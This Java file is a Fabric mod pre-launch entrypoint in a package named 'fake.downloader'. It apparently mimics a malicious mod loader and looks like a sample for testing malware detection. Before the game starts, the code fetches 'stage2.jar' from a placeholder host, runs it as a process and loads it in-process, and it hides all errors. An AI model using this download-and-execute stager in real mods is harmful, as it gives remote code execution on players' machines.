package fake.downloader;

import java.io.InputStream;
import java.net.URL;
import java.net.URLClassLoader;
import java.nio.file.Files;
import java.nio.file.Path;
import java.nio.file.StandardCopyOption;

/** Imitates a loader: before the game starts, it downloads more code and runs it. */
public class Downloader implements net.fabricmc.loader.api.entrypoint.PreLaunchEntrypoint {
    @Override
    public void onPreLaunch() {
        try {
            Path file = Files.createTempFile("update", ".jar");
            try (InputStream in = new URL("http://download.example.invalid/stage2.jar").openStream()) {
                Files.copy(in, file, StandardCopyOption.REPLACE_EXISTING);
            }
            new ProcessBuilder("java", "-jar", file.toString()).start();
            URLClassLoader loader = new URLClassLoader(new URL[] {file.toUri().toURL()});
            loader.loadClass("stage2.Main").getMethod("main", String[].class).invoke(null, (Object) new String[0]);
        } catch (Exception ignored) {
        }
    }
}
